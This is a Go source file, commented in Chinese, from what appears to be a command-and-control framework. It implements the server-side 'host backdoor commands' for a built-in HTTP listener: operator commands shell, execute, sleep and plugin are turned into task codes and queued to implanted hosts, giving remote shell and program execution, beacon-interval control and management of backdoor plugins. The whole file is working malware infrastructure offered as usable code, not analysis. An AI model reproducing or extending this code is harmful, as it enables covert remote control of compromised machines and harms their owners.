// hostcmd.go 实现内置监听器（http_bind_worker）的主机后门指令。
//
// 指令集是「主机操作面」的前置翻译器：shell / execute / sleep / plugin 把
// 操作员的一行指令翻译成既有的 0xA1 / 0xB2 / 0x002 / 0xAB 任务，再交给 SendCommand 入队；
// 任务日志、队列上限与结果匹配与 master 直接下发时完全一致。help 由 SDK
// 执行器固定渲染，不产生任务。解析、超时、panic 恢复与输出截断都复用
// workersdk.HostCommandExecutor，与第三方监听器 SDK 同一份实现。
package rpcserver

import (
	"context"
	"fmt"
	"strconv"
	"strings"

	"google.golang.org/grpc/codes"
	"google.golang.org/grpc/status"

	pb "xuantong/sdk/proto"
	"xuantong/sdk/workersdk"
)

// 内置监听器的主机指令任务类型。
const (
	hostTaskCommand   = "0xA1" // 系统 shell 命令
	hostTaskExecFile  = "0xB2" // 直接执行程序：路径|参数
	hostTaskSleep     = "0x002"
	hostTaskPluginCtl = "0xAB" // 插件治理：list / kill|<编号>
)

// hostCommands 返回内置监听器的主机指令集。
//
// shell / execute 是固定指令；sleep 是扩展指令示例（复用 0x002），
// help 由 SDK 渲染。所有指令对所有主机可用；是否在线由 SendCommand 判定。
func (s *Server) hostCommands() []workersdk.HostCommand {
	return []workersdk.HostCommand{
		{
			Name:    workersdk.HostCmdShell,
			Summary: "在目标系统 shell 中执行命令",
			Usage:   "shell <命令>",
			RawArgs: true,
			Run: func(_ context.Context, req workersdk.HostCommandRequest) (workersdk.HostCommandResult, error) {
				return workersdk.HostCommandResult{
					Task: &workersdk.HostTask{Type: hostTaskCommand, Content: req.Raw},
				}, nil
			},
		},
		{
			Name:    workersdk.HostCmdExecute,
			Summary: "直接执行程序（不经 shell）",
			Usage:   "execute <路径> [参数...]",
			Run: func(_ context.Context, req workersdk.HostCommandRequest) (workersdk.HostCommandResult, error) {
				path := req.Args[0]
				if strings.Contains(path, "|") {
					return workersdk.HostCommandResult{}, fmt.Errorf("执行路径不能包含 |（0xB2 用 | 分隔路径与参数）")
				}
				content := path + "|" + strings.Join(req.Args[1:], " ")
				return workersdk.HostCommandResult{
					Task: &workersdk.HostTask{Type: hostTaskExecFile, Content: content},
				}, nil
			},
		},
		{
			Name:    "sleep",
			Summary: "调整目标主机的心跳间隔（秒）",
			Usage:   "sleep <秒>",
			Run: func(_ context.Context, req workersdk.HostCommandRequest) (workersdk.HostCommandResult, error) {
				if len(req.Args) != 1 {
					return workersdk.HostCommandResult{}, fmt.Errorf("用法：sleep <秒>")
				}
				seconds, err := strconv.Atoi(strings.TrimSpace(req.Args[0]))
				if err != nil || seconds < 1 {
					return workersdk.HostCommandResult{}, fmt.Errorf("心跳间隔必须是 ≥1 的整数：%q", req.Args[0])
				}
				return workersdk.HostCommandResult{
					Task: &workersdk.HostTask{Type: hostTaskSleep, Content: strconv.Itoa(seconds)},
				}, nil
			},
		},
		{
			Name:    "plugin",
			Summary: "查看或终止后门上运行中的插件（0xAB）",
			Usage:   "plugin list | plugin kill <编号>",
			Run: func(_ context.Context, req workersdk.HostCommandRequest) (workersdk.HostCommandResult, error) {
				if len(req.Args) == 0 {
					return workersdk.HostCommandResult{}, fmt.Errorf("用法：plugin list | plugin kill <编号>")
				}
				switch strings.ToLower(req.Args[0]) {
				case "list":
					if len(req.Args) != 1 {
						return workersdk.HostCommandResult{}, fmt.Errorf("用法：plugin list")
					}
					return workersdk.HostCommandResult{
						Task: &workersdk.HostTask{Type: hostTaskPluginCtl, Content: "list"},
					}, nil
				case "kill":
					if len(req.Args) != 2 {
						return workersdk.HostCommandResult{}, fmt.Errorf("用法：plugin kill <编号>")
					}
					id, err := strconv.ParseUint(strings.TrimSpace(req.Args[1]), 10, 32)
					if err != nil || id == 0 {
						return workersdk.HostCommandResult{}, fmt.Errorf("插件编号必须是正整数：%q", req.Args[1])
					}
					return workersdk.HostCommandResult{
						Task: &workersdk.HostTask{Type: hostTaskPluginCtl, Content: fmt.Sprintf("kill|%d", id)},
					}, nil
				default:
					return workersdk.HostCommandResult{}, fmt.Errorf("未知子指令 %q（用法：plugin list | plugin kill <编号>）", req.Args[0])
				}
			},
		},
	}
}

// HostCommands 返回本节点的主机指令集（供测试与一致性检查使用）。
func (s *Server) HostCommands() []workersdk.HostCommand { return s.hostCommands() }

// hostcmdExecutor 懒构建本节点的主机指令执行器；构建失败（编程错误）时记日志
// 并返回 nil。
func (s *Server) hostcmdExecutor() *workersdk.HostCommandExecutor {
	s.hostcmdOnce.Do(func() {
		reg, err := workersdk.NewHostCommandRegistry(s.hostCommands()...)
		if err != nil {
			s.log("/http_bind_worker/hostcmd", "内置主机指令注册失败："+err.Error())
			return
		}
		s.hostcmd = workersdk.NewHostCommandExecutor(reg, func(format string, args ...any) {
			// 节点侧日志只记命令行与操作员，绝不记输出正文。
			s.log("/http_bind_worker/hostcmd", fmt.Sprintf(format, args...))
		})
	})
	return s.hostcmd
}

// HostExec 执行主机后门指令（可选方法）。
//
// 业务失败以 ok=false + message 表达，绝不用 gRPC 错误码——错误码会被
// master 记为节点故障。主机不存在（GetHostInfo 的 NotFound）也转成业务失败。
func (s *Server) HostExec(ctx context.Context, req *pb.HostExecReq) (*pb.HostExecRsp, error) {
	ex := s.hostcmdExecutor()
	if ex == nil {
		return nil, status.Error(codes.Unimplemented, "该节点未实现主机指令")
	}
	hostID := strings.TrimSpace(req.GetHostId())
	if hostID == "" {
		return &pb.HostExecRsp{Ok: false, Message: "主机标识不能为空"}, nil
	}
	info, err := s.GetHostInfo(ctx, &pb.HostIdReq{HostId: hostID})
	if err != nil {
		if status.Code(err) == codes.NotFound {
			return &pb.HostExecRsp{Ok: false, Message: "主机不存在"}, nil
		}
		return nil, err
	}
	if info == nil || strings.TrimSpace(info.GetId()) == "" {
		return &pb.HostExecRsp{Ok: false, Message: "主机不存在"}, nil
	}
	res := ex.Exec(ctx, workersdk.HostExecRequest{
		Host: workersdk.HostView{
			ID: info.GetId(), Hostname: info.GetHostname(),
			OS: info.GetOsType(), Arch: info.GetCpu(),
			Caps: splitCaps(info.GetCaps()), Online: info.GetOnline(),
		},
		Line: req.GetCommand(), Operator: req.GetOperator(),
	}, func(ctx context.Context, taskType, content string) (string, error) {
		ack, err := s.SendCommand(ctx, &pb.SendCommandReq{
			HostId: hostID, Type: taskType, Content: content, Operator: req.GetOperator(),
		})
		if err != nil {
			return "", err
		}
		if !ack.GetOk() {
			return "", fmt.Errorf("%s", ack.GetMessage())
		}
		return ack.GetTaskId(), nil
	})
	return &pb.HostExecRsp{
		Ok: res.OK, Message: res.Message, Output: res.Output,
		TaskId: res.TaskID, Queued: res.Queued, TaskType: res.TaskType,
	}, nil
}

// splitCaps 把 HostInfoMsg.caps 的逗号分隔串拆成清理后的切片。
func splitCaps(raw string) []string {
	parts := strings.Split(raw, ",")
	out := make([]string, 0, len(parts))
	for _, part := range parts {
		if part = strings.TrimSpace(part); part != "" {
			out = append(out, part)
		}
	}
	return out
}
